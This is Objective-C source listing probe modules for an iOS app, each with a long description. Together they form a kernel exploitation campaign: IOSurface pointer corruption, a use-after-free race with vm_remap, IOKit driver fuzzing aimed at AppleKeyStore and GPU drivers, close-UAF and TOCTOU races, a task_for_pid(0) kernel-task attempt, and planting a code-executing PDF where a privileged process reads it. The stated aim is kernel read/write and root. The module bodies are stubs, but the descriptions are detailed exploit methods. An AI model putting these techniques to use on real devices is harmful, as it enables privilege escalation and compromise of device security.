    [self.modules addObject:@{@"name":@"IOSurface pointer corruption", @"desc":@"corrupts the kernel pointer IOSurfaceCreate puts in our heap and drives every entry point that could dereference it. The source hunt found IOSurfaceCreate is the ONLY operation that adds a kernel-heap pointer to our address space - deterministically, on demand, stable across runs. That matters because the IOSurface object lives in OUR heap and the kernel writes a pointer into it: a pointer the kernel hands us and we can overwrite is exactly what turns in-process arbitrary write into a kernel dereference of a value we chose. Creates one surface, finds the pointer it introduced, dumps the whole object with the IOSurfaceRef address for reference so the offset is identified, then overwrites the pointer and drives lock, unlock, base address, width, ID, alloc size, bytes per row, plane count, seed and in-use, reporting each return value and whether the process survived, then restores and verifies.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurf corrupt") ?: RunModule(@"iosurf corrupt"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface object layout", @"desc":@"decides whether the kernel pointer lives inside the IOSurface object itself. The corruption run found a kernel-range value in our heap and overwrote it, which hung the app - but that value was simply the first strict hit anywhere in the address space, not a field of the IOSurface object, and corrupting an arbitrary 8 bytes in some framework's data is not a targeted dereference. Creates a surface, takes the IOSurfaceRef pointer, and scans a window of +-0x2000 bytes around it for kernel-range values, reporting the offset from the object base for every hit and the nearest one, then dumps the object's own first 0x80 bytes for the record. If nothing is inside the object, the leak is incidental and there is no field of ours to aim at.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurf layout") ?: RunModule(@"iosurf layout"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Permission-gate selector probe", @"desc":@"drives the write sites with length and offset structs to find out whether the 0xe00002c7 gate is purely a permission check or whether it also reads the argument. The selector sweep found 3584 answers of 0xe00002c7 across the reachable surface - those are the write sites, behind what looks like a permission gate, and a driver that answers NotPermitted for a malformed struct and something else for a well-formed one is reading our fields, and a field it reads is a field it may trust. Finds every selector that answers 0xe00002c7 on every openable client at types 0..3, then feeds each a 256-byte struct carrying a length or offset-shaped value at every 8-byte position in turn, and reports any case where the return code moves off 0xe00002c7.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"gate probe") ?: RunModule(@"gate probe"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface inner struct (kptr at +0x058)", @"desc":@"follows the IOSurface inner struct to the per-surface kernel pointer, using the layout the public 27.0.1 research publishes. That research explains our own finding exactly: IOSurfaceCreate is the only operation that adds a kernel-range value to our address space, and it is the kernel pointer at inner-struct +0x058. Our earlier probe scanned +-0x2000 bytes around the IOSurfaceRef and found nothing, because the inner struct is a SEPARATE allocation reached through a userspace pointer in the object - and our own object dump already shows +0x08 = 0x144fe8c40, a pointer into our heap. Looks for the MUTZ and MUTZMUTZ magics at +0x028 and +0x060, the kernel pointer at +0x058, and the API-reflected fields at +0x090 allocSize, +0x098 width, +0x0a0 height, +0x0a8 bytesPerRow. A hit means a per-surface kernel pointer at a known offset in a structure we can reach.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurf inner") ?: RunModule(@"iosurf inner"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface API reflection test", @"desc":@"confirms the kernel reads the dimension fields from the inner struct we can write. The inner-struct probe matched the published layout exactly - MUTZ at +0x028, sentinel at +0x050, kernel pointer at +0x058, MUTZMUTZ at +0x060, surfaceID at +0x088, allocSize at +0x090, width at +0x098, height at +0x0a0, bytesPerRow at +0x0a8, BGRA at +0x0b8, flags at +0x0d0 - and those four dimension fields held exactly the values the IOSurface API reported, so the kernel reads them from a struct that lives in OUR heap. Verifies the magics, then overwrites each reflected field in turn and reads it back through the API: if the returned value follows ours, a field the kernel trusts is ours to set, which is the primitive the public 27.0.1 research calls CopyAllValues kread.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurf reflect") ?: RunModule(@"iosurf reflect"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface kernel-pointer dereference", @"desc":@"finds which IOSurface operation dereferences the per-surface kernel pointer, now that the pointer is known to sit in a struct we can write. The reflection test proved the decisive thing: the inner struct lives in our heap, the kernel reads its dimension fields from it (writing 0xdead0000 into +0x098 made IOSurfaceGetWidth return 3735879680), and the same struct holds the kernel pointer at +0x058. So the pointer is in a structure we can write - if an operation follows it, pointing it at an address of our choosing turns in-process arbitrary write into a kernel read or write. Keeps the original pointer, substitutes four controlled kernel addresses in turn - the known static kernel base for this build, the address our own leak found, a per-surface pointer we have seen, and the bare kernel range - and drives lock, unlock, base address, getID, alloc size and a pixel write through the base address, reporting each result and restoring the pointer.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurf kptr") ?: RunModule(@"iosurf kptr"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface UAF race (CVE-2026-112477)", @"desc":@"runs the free-and-reuse race the public 27.0.1 research documents, now that our own probes located the target exactly - the inner struct via IOSurfaceRef+0x08 with MUTZ at +0x028, the kernel pointer at +0x058, MUTZMUTZ at +0x060 and the API-reflected dimensions at +0x090..+0x0a8 - so the missing piece is the race, not the layout. cleanup_surface removes the object from the shared registry list late, so a second thread that re-registers the same surface while cleanup runs leaves a dangling owner pointer; V_TEARREG is the variant with the best measured rate (1584/1584). Phase 1 records 64 inner addresses and the value at +0x098, phase 2 races six threads creating and releasing surfaces with identical properties, phase 3 re-reads every recorded address looking for a value that changed or turned into a kernel pointer, phase 4 sweeps the recycled slots. Scope is honest: the same research states kwrite is NOT achieved and the inner struct is a one-way mirror, so this looks for a read and a separate write path is still needed for root.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurf race") ?: RunModule(@"iosurf race"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOSurface stale vm_remap", @"desc":@"adds the piece the race was missing. The race now completes end to end - 8 surfaces, 360 raced, 8/8 slots reused - and produces nothing, because without vm_remap the freed slot is simply taken by the next IOSurface, which writes its own dimensions there. The public research is explicit that vm_remap is what makes it work: it creates a second virtual mapping to the same physical page, ABOVE the zone allocator, so when the zone frees the slot the allocator does not know about the extra mapping and a same-type allocation reclaims the slot while its data lands in a page we can still read. That is how the leak appears at +0x098. Creates a surface, verifies MUTZ, remaps the page holding its inner struct to a fresh address, frees the surface, races new surfaces into the slot, then reads the whole remapped page for magics and kernel pointers, and reports remap+0x098.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iosurf remap") ?: RunModule(@"iosurf remap"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Cross-connection selector race", @"desc":@"first branch under the new charter, which forbids public PoCs. A driver keeps per-connection state, so closing one connection while another floods selectors on the same service may make the driver walk a structure that is being torn down - the shape behind the known AppleKeyStore and AppleJPEGDriver bugs, but never swept across every openable connection we have. Builds the connection list from the plane walk with no name lookups, then for each service opens two connections, records a quiet baseline for selectors 0..63, floods one from four threads while repeatedly closing a third underneath, and reports any selector whose raced code differs from the baseline. Every step is logged before it happens.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"conn race") ?: RunModule(@"conn race"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Post-close selector use", @"desc":@"drives the shape the first racer missed. Flooding a different connection than the one being closed does not exercise the known-dangerous form: the mach port stays valid after IOServiceClose while the object is already freed, and a selector called on that port dereferences freed state. That is the classic close-UAF and it had not been tried systematically here. For every openable service this records a quiet baseline, then for each selector X opens a connection, calls X, closes it, and calls X again on the dead port; then repeats with a different selector Y on the dead port to test sequencing. Every code that differs from the baseline is reported.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"post close") ?: RunModule(@"post close"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleJPEGDriver live selector walk", @"desc":@"isolates the cause of the sel=60 block. The post-close run blocked on AppleJPEGDriver selector 60 called on a closed connection - ten minutes of silence with the process alive and the UI rendered, so the thread was genuinely stuck inside the driver - but that does not show the closed state is required: sel=60 may block on a live connection too. Drives the same selector on a LIVE connection, announcing every call before it happens, so the log ends on whichever selector blocks or reaches the end and proves the closed state is what matters.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg live") ?: RunModule(@"jpeg live"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Volume fuzz (all connections, input shapes)", @"desc":@"the head-on branch. Every selector sweep so far used flat filler and only ever drove about ten of the 162 openable connections deeply - the rest, AppleCLCD2, IOHIDEventDriver, AppleM68Buttons, AOPTouchHIDDriver, AppleProxHIDEventDriver, AppleSPUCT725, AppleSPUVD6287 and dozens of HID instances, were opened and never driven because no public PoC points at them, which is exactly where nobody has looked. The oracle is not whether a filler value changes the code, already done, but whether the code depends on the SHAPE of the input: empty, scalar, small struct, nested-pointer struct, length-prefixed blob, and buffers at 8/64/256/1024/4096 bytes. A selector whose answer tracks the shape is parsing structure, and structure parsing is where the bugs are. Each service and selector is announced before its sweep so a hang is localised.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"volume fuzz") ?: RunModule(@"volume fuzz"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleJPEGDriver sel=4/5 size threshold", @"desc":@"finds the exact byte where the two selectors the volume fuzz found start parsing. Both answer only at 4096 bytes - sel=4 gives 0xe00002bc and sel=5 gives 0xe00002cc, a code seen nowhere else in the whole campaign - while every smaller shape returns the baseline 0xe00002c2, so a threshold sits between 1024 and 4096. A size check that can be located is a size check that can be probed: if the driver accepts N bytes but validates only a prefix, or the check is off-by-one at the boundary, the boundary is the bug. Walks 1024..4096 in 128-byte steps and 8..1024 in coarse steps, reporting every code change.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"jpeg threshold") ?: RunModule(@"jpeg threshold"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"PDF rights probe", @"desc":@"tests whether a PDF can be given rights, and whether it can be placed where a more privileged process reads it - because the chain already executes code in-process from a PDF, so a PDF opened by a privileged process would run the chain there. Measures what the sandbox permits on the file itself: chmod, chown, setuid bit, extended attributes including com.apple.provenance, and whether it can be linked into /var/mobile/Media, /tmp, /var/mobile/Library or /private/var/tmp. The second half is the one that matters for root and is expected to be refused, but it is measured rather than assumed.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"pdf rights") ?: RunModule(@"pdf rights"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Kernel inventory (full, by class)", @"desc":@"takes the kernel apart piece by piece. The plane walk recorded only names and which ones open, but cutting the surface into meaningful pieces needs the driver CLASS, because the class groups services into families and the family is the unit of analysis. Walks the plane and records for every entry the registry name, IOClass, IOProviderClass and which user-client types 0..7 can be opened from this sandbox, writing it all to Documents/kernel_inventory.txt as it happens because a panic kills the streamed stdout but not the file. Tallies by IOClass prefix.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"kernel inventory") ?: RunModule(@"kernel inventory"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"IOKit symbol table", @"desc":@"closes the async-dispatch branch by measurement rather than by giving up. The async module reported IOConnectAsyncMethod=ABSENT from dlsym and then died on the first connection, but that death is not evidence about the async path, because the module also made synchronous calls with a NULL output buffer which the volume fuzz never did - so the crash has an innocent explanation of its own. This resolves every IOKit entry point with dlsym and makes no calls at all, so nothing can kill it. If the async entry points are genuinely absent from IOKit on 26.2 then IOExternalAsyncMethodDispatch cannot be driven from an app and the branch is finished.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"iokit symbols") ?: RunModule(@"iokit symbols"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Trap dispatch table sweep", @"desc":@"drives the third IOKit dispatch table, which no sweep in this campaign has ever touched. externalMethod is measured and asyncMethod is measured closed, but IOConnectTrap0 through IOConnectTrap6 are all exported even though the generic IOConnectTrap is not - and a trap index resolves through the user client's own trap lookup, a different table from the selector table the sync sweeps walk. So a trap index that answers is a code path those sweeps were structurally unable to see. The oracle compares against the bad-index error, and phase 2 checks whether the arity changes the answer, because a trap that validates its arguments differently per arity is parsing structure. Every call is announced first so a hang names the connection and the index.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"trap sweep") ?: RunModule(@"trap sweep"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Length-prefix probe (is the count validated)", @"desc":@"moves the search from the dispatch layer, which is now fully accounted for, to the drivers behind it. The question there is not which selectors answer - the volume fuzz answered that across 64800 calls - but whether the driver trusts a length it was handed. A driver parsing a length-prefixed structure reads a count from word 0 and indexes that many words; if the count is not bounds-checked, the count IS the bug, and sending one larger than the struct makes the driver read past the buffer it was given. Sweeps 23 embedded counts chosen to bracket the boundary from every side, against a count-0 baseline, so a selector whose answer tracks the count is parsing a length-prefixed format and the changing counts localise the check. The volume fuzz sent exactly one length value, so it could see that a selector parsed structure but not where the boundary sits.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"length probe") ?: RunModule(@"length probe"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Selector sequencing (does one selector enable another)", @"desc":@"the charter's untried branch 2, and the one the length-probe negative made more important rather than less. That probe found no selector on any reachable connection whose answer tracked a length count in word 0; one reading of that is the parse is simply not reachable yet, because a selector that only reads its input structure after a predecessor put the driver into a state where it looks would answer identically whether or not the count is meaningful. So the question is whether the answer to B depends on whether A ran first. Every sweep so far drove one selector per connection, which cannot see this at all: a state machine where the single step is safe and the pair is not is invisible to single-step measurement. Uses a fresh connection per predecessor so the state under test is exactly A ran once rather than accumulated history - the mistake that made the JPEG size-threshold lead unreproducible.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"selector seq") ?: RunModule(@"selector seq"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Memory mapping and data queue", @"desc":@"drives the only surface left with live symbols on it. externalMethod is measured across 590,400 calls, asyncMethod is closed because all three entry points are unexported, trap is closed in practice because no index can be passed, length-prefix is closed with zero responses across 23 counts, and selector sequencing is closed with zero state-dependent answers. IOConnectMapMemory, IODataQueuePeek and IODataQueueEnqueue are all exported and nothing has ever been mapped. A driver that maps memory hands over a region the kernel also sees, and a region carrying a data-queue header carries a size, a head and a tail; if those are not bounded by the region actually mapped, IODataQueuePeek computes an entry pointer outside the mapping, which is a kernel-side out-of-bounds read reachable purely by asking for the mapping. The oracle is the header itself, compared against the size the kernel reported.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"memory map") ?: RunModule(@"memory map"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Selector then map pairs", @"desc":@"tests whether a memory mapping is gated on driver state. Memory mapping returned 0 of 2400 attempts on fresh connections, but that is not the same as no connection maps memory - GPU, camera and codec drivers all expect a resource to be allocated by a selector first, and only then does the mapping succeed, so a fresh connection tests the case least likely to work. The selector-sequencing sweep could not have seen this because that measurement compared return codes, and a selector that arms a mapping would leave every return code identical while changing whether IOConnectMapMemory succeeds: two different calls, two different oracles. Runs one selector per fresh connection and then attempts eight mapping indices on it.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"selector then map") ?: RunModule(@"selector then map"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"All user-client types sweep", @"desc":@"closes charter branch 5, which was recorded as open and then quietly satisfied by a walk that checked openability rather than behaviour. The volume fuzz's collection loop opens types 0..7 and stops at the first that succeeds, then sweeps selectors on that one type only - so for any service that opens at type 0, types 1 through 7 were opened once, closed, and never driven again. A user-client type is not a cosmetic variation: IOServiceOpen hands the driver a type and the driver picks a different user-client class for different types, and a different class means a different selector table. Sweeping one type and calling the service covered is a claim the measurement does not support. Drives all 8 types on every connection with the same input shapes the volume fuzz used, so results are directly comparable.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"all types") ?: RunModule(@"all types"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"High user-client types (8..15)", @"desc":@"the one part of charter branch 5 still open. The all-types run drove 0..7 and proved the type makes no difference for any driver that opens at more than one, but the plane walk only ever tried 0..7, so types 8..15 have never been attempted on any connection. That is a genuine remaining gap and it is cheap: 150 connections by 8 more types.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"high types") ?: RunModule(@"high types"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Close connection under load", @"desc":@"charter branch 7. Many connections to one service, then close them while another connection hammers the same service. The dangerous form is the port staying valid after IOServiceClose while the object is freed. Bounded on purpose: the user asked not to send the device into a panic and this is the branch most likely to cause one, so the load is small, the closes are one at a time, and the run stops at the first anomaly rather than pushing through it. An anomaly is a return code appearing nowhere else, not a crash - the crash would be the failure mode, not the result.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"close load") ?: RunModule(@"close load"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"TOCTOU on our own argument buffer", @"desc":@"charter branch 6, and the one that could turn the proven in-process arbitrary write into a kernel write. A second thread mutates the argument buffer while a call is in flight; if the driver reads the buffer after the kernel copied it into the message nothing changes, and if it reads it while it is still ours the answer tracks the mutation and there is a window. Measured rather than assumed, because the honest expectation is the negative - IOConnectCallStructMethod copies the struct into the mach message before the driver ever sees it - and recording that as a measured negative is worth more than assuming it, since it is the last construction that could have produced a kernel-side race from an app.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"toctou") ?: RunModule(@"toctou"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore at types 8..15", @"desc":@"drives a selector set no sweep in this campaign had ever reached. The high-types run found AppleKeyStore answers selectors 0, 1 and 16 with KERN_SUCCESS at every one of types 8 through 15, and those selectors were reached by nothing before because every sweep drove the first type that opened while the plane walk never probed past 7 - two independent gaps stacked and made an entire answering selector set unreachable. AppleKeyStore is the keystore driver and the file header records a close-UAF on it as the reason it is on the target list. Unlike every previous sweep this captures the OUTPUT BYTES, because a selector that answers is handing something back and the shape of what it hands back is the next measurement.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"keystore high") ?: RunModule(@"keystore high"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore shape sweep", @"desc":@"finds the input shape the keystore driver's high types will accept. AppleKeyStore at types 8..15 recognises eighteen selectors that types 0..7 exposed essentially none of; three succeed and fifteen return 0xe00002c1, a code that has appeared nowhere else in this entire campaign and that means recognised but the argument is wrong. Every shape swept so far was a fixed filler pattern at a fixed size, so the content never varied - only the length did. This varies the content: the first word across the whole plausible opcode range, then the second with the first held at several values, with the rest of the struct zeroed so a change is attributable to that one word. On a keystore driver a selector that accepts a crafted input is where a keychain path lives.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"keystore shape") ?: RunModule(@"keystore shape"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore scalar arguments", @"desc":@"tests the one untried half of the driver ABI. The struct-only sweep found nothing across 371736 calls: word0 0..1023, word1 0..255 and input length 0..128 all produced zero change. Of the three possible locations for the gate, a value carried in a scalar argument rather than the struct has never been tried, and it is the most likely, because every sweep in this campaign used IOConnectCallStructMethod which passes no scalars at all. A keystore driver's ABI is conventionally scalar[0] = operation and scalar[1] = key class with the struct carrying key material, so a driver reading its operation from the scalar array would reject every struct-only call identically no matter what the struct contains - exactly the flat result observed. The baseline is taken from the first actual call rather than a constant, fixing the reporting bug that made the previous run claim 1080 changes when there were none.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"keystore scalar") ?: RunModule(@"keystore scalar"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AppleKeyStore sequencing (high types)", @"desc":@"tests whether the fifteen locked selectors are gated on a predecessor. Three constructions have failed to move them: struct content across word0 0..1023 and word1 0..255, struct length 0..128, and scalar values 0..255 with scalar count 0..4. The scalar sweep also settled something honest - the 55296 accepted calls were all on sel=0/1/16, which already accepted through the struct path, so the scalar half moved nothing. What remains untried is the sequencing question applied to the high types rather than the low ones: a keystore driver plausibly requires a session or key to be established before an operation selector will run, and the selector that establishes it would leave every return code identical while changing whether the operation selector accepts. One fresh connection per predecessor, the predecessor called once with scalars present, then the fifteen locked selectors tried. Cheap by design, under 8000 calls, so the whole space is covered rather than sampled.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"keystore seq") ?: RunModule(@"keystore seq"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Length-prefix probe at 1024/4096", @"desc":@"repeats the count sweep at the size where parsing actually happens. The first length probe used a 64-byte struct and found nothing across 172800 calls, but that negative is weaker than it looked and the reason is my own construction: the volume fuzz had already shown AppleJPEGDriver sel=4 and sel=5 answer only at 4096 bytes, every smaller shape returning the baseline, so a 64-byte struct never reached a selector that parses structure at all. The count sweep therefore tested a size where the parse does not happen. This runs it at 1024 and 4096 bytes, where the shape-sensitive selectors live.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"length big") ?: RunModule(@"length big"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Output-size sweep", @"desc":@"varies the one argument position no sweep has ever touched. Six sweeps drove the input side of the ABI thoroughly - struct content across word0 0..1023 and word1 0..255 at 64 and at 1024/4096 bytes, struct length 0..128 and the shape sizes, scalar values and count, and all 64 predecessors on the high types - but the OUTPUT side was constant in every one: the declared output size was always the same generous value, so no sweep ever asked a driver to write into a buffer smaller than it wants to write. A driver that takes the declared output size as the number of bytes it may write and then writes a fixed amount anyway is the classic overflow, and it is invisible to every sweep that declares a generous buffer. Sweeps the declared size from 4096 down to 0 against a generous-buffer baseline, and separately flags any driver that sets the size beyond what was declared.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"output size") ?: RunModule(@"output size"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Output-size threshold walk", @"desc":@"locates the exact boundary on the four selectors the output-size sweep found reading it. AppleJPEGDriver sel=4 and sel=5, AGXAcceleratorG13P_B0 sel=8 and AppleM2ScalerCSCDriver sel=0 all change their answer based on the declared output size, which is the first time in this campaign a selector has responded to an argument position that had never been varied. A driver that compares the declared size against a constant before it writes is checking a boundary, and a boundary that can be located can be probed: if the check is off by one at the edge, the byte either side of it is the bug. Walks the declared size one byte at a time from 0 to 4096 and reports only the bytes where the code changes, so the boundary is a number rather than a range. The result is written to a file as well as the log because the device syslog truncates long lines and the previous run's detail was lost to exactly that.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"output threshold") ?: RunModule(@"output threshold"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Output content at the boundary", @"desc":@"dumps what the driver hands back at the exact boundary the threshold walk located. AppleJPEGDriver sel=4 and sel=5 at exactly 4096, AGXAcceleratorG13P_B0 sel=8 at exactly 88 and AppleM2ScalerCSCDriver sel=0 at exactly 1. These are exact sizes, not minimums - the code is the error value for every byte either side and the success value only at that one number - so a driver that demands an exact output size is checking outSize != N, and the next question is what it writes once the check passes. No sweep in this campaign has captured output content for these four: every one recorded the return code and discarded the payload, the same blind spot that made the keystore run unable to tell a real data path from a success that hands nothing back. Dumps at the boundary and at boundary plus and minus one, so an off-by-one that changes what is written rather than what is returned would be visible.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"output content") ?: RunModule(@"output content"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"Input content at the boundary", @"desc":@"sweeps input content at the sizes the threshold walk located, where the selector actually engages. Every content sweep in this campaign used arbitrary input sizes, which turns out to have been testing the input where the selector does not run: AppleJPEGDriver sel=4 and sel=5 answer only when input size is 4096 AND declared output size is 4096, and AGXAcceleratorG13P_B0 sel=8 needs input at least 256 and output at least 88. So a content sweep run at the boundary is meaningful for the first time. Sweeps word0 across 0..1023, a length-prefix pattern, and nested-pointer fills, comparing against a zeroed baseline at the same size, and captures the output as well as the code because the previous run established these selectors hand nothing back - so a change in what they write rather than what they return is the thing to watch for.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"boundary content") ?: RunModule(@"boundary content"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX sel=8 parity verification", @"desc":@"verifies rather than assumes the parity hypothesis on the first content-dependent selector found on the whole surface. The boundary content sweep found AGXAcceleratorG13P_B0 type=1 sel=8 answering differently depending on input content at in=256/out=88: word0=130 errors and word0=131 succeeds, and the length-prefix values 0, 16 and 4096 fail while 1, 4095 and 0x7fffffff succeed. Even values fail and odd values succeed in every case observed, which is the signature of a low-bit check on word0. Drives every value of word0 across 0..65535 and classifies by returned code, so a clean split confirms the claim and a counterexample refutes it. A clean split means the driver reads word0 and branches on its low bit, which is a real parser and therefore a real surface. Then asks the same question of word1, and whether any value produces output at all.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx parity") ?: RunModule(@"agx parity"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX sel=8 every input word", @"desc":@"sweeps every word position on the one selector that reads content. AGXAcceleratorG13P_B0 type=1 sel=8 is the first selector in this campaign whose answer depends on input content, and the verification pinned it down: in >= 256 and out >= 88 to engage, word0 = 130 is the only rejected value in 0..65535, word1 has no effect, and nothing is handed back. But the input is 256 bytes and only words 0 and 1 have ever been swept. A driver that reads a 32-word structure and branches on one of them will usually read several, and the ones that matter for a write are rarely the first two. Sweeps all 64 four-byte words and all 32 eight-byte words independently, each across a value set spanning boundary values, small and large integers and pointer-like values, so a change is attributable to that one position.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"all words") ?: RunModule(@"all words"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX sel=8 bit-11 verification", @"desc":@"verifies the bit-11 hypothesis on the second content-dependent field rather than adopting it. The all-words sweep found word 5 at byte offset 20 discriminates on bit 11: 0x00000000-0x7ff, 0x1000-0x100000, 0x80000000 and 0x41414141 all have bit 11 clear and succeed, while 0x800-0xfff, 0x7fffffff, 0xffffffff and 0xcafebabe all have it set and fail. Every observed point fits bit 11 and nothing else fits them all - but the parity hypothesis on word0 also fitted every point observed and was refuted by the full sweep, so this one gets the same treatment. Sweeps word5 across 0..65535 classified by returned code and tests the split against bit 11 specifically, then asks the same question of every other word offset with word5 held at an accepting value.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"bit 11") ?: RunModule(@"bit 11"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX sel=8 every word at larger inputs", @"desc":@"repeats the per-word sweep at input sizes beyond the one the volume fuzz happened to try. AGX sel=8 is fully characterised at in=256/out=88 - two live fields, offset 0 with value 130 rejected and offset 20 with bit 11, and no effect from the other 62 words - but 256 is the size the volume fuzz happened to try, not a size chosen because the parser stops there. A driver reading a length-prefixed structure reads further into a larger input, and the fields that matter for a write are rarely in the first 64 bytes. Sweeps every four-byte word at 256, 512, 1024, 2048 and 4096 with out held at the accepting 88, each word varied alone across the value set and word0 and word5 held at accepting values so a change is attributable to that one position.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"big words") ?: RunModule(@"big words"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"task_for_pid(0) kernel task", @"desc":@"tests whether the measured sysctls are telling the truth. Kernel posture read two sysctls from the device: security.mac.task_for_pid_allow = 1 and security.mac.unrestrictfs = 1. task_for_pid_allow is the switch that permits task_for_pid for any task rather than only for tasks with the entitlement, and pid 0 is the kernel task - a port to which is a full kernel read/write primitive, exactly what the root patch module says it needs and does not have. The task_for_pid sweep found 0/600 pids openable, which looks contradictory, so this measures the contradiction directly: re-reads both sysctls, tries task_for_pid on pid 0 and on a spread of pids with the codes visible, and if a port comes back immediately tries mach_vm_read and mach_vm_write on it to confirm the port is usable rather than merely granted.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"tfp0 kernel") ?: RunModule(@"tfp0 kernel"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"MIG routine-ID sweep (privileged daemons)", @"desc":@"maps the dispatch tables of the 13 privileged Mach services that answer from inside the container, without needing any daemon schema. The obvious obstacle to probing a MIG server is that the schema lives in the daemon binary, but it does not need to be known to MAP the server: MIG dispatches on msgh_id and an unknown routine returns MIG_BAD_ID (-300) while a known one returns something else, so sweeping the routine ID and classifying the reply enumerates the dispatch table with no schema at all. The message is deliberately minimal and well-formed - a header plus a small fixed body with a reply port - so a server that validates its input gets a valid-looking request rather than something malformed, which matters because a malformed message to a root daemon is how a panic happens.", @"status":@"PIVOT", @"block":[^{ return RunKernelPath(@"mig sweep") ?: RunModule(@"mig sweep"); } copy], @"auto":@(NO)}];
    [self.modules addObject:@{@"name":@"AGX sel=8 payload", @"desc":@"dumps what the one content-parsing selector on the surface actually writes, which has never been looked at. AGX sel=8 is fully characterised - in >= 256 and out >= 88 to engage, word0 = 130 the only rejected value, word5 bit 11 the discriminator, and reported == declared - and that last was read as nothing is handed back. The reading was never checked, because the content dump wrote its hexdump to the on-device file and the log echo deliberately skipped the hex lines to keep the output small. Dumps the payload directly to the log at the boundary, with filler input so a payload that echoes the input is visible, and with word5 bit 11 set to the rejecting value so a payload that changes with the field is visible. 88 bytes is eleven lines of sixteen, which fits inside what the device syslog carries.", @"status":@"KERNEL", @"block":[^{ return RunKernelPath(@"agx payload") ?: RunModule(@"agx payload"); } copy], @"auto":@(NO)}];
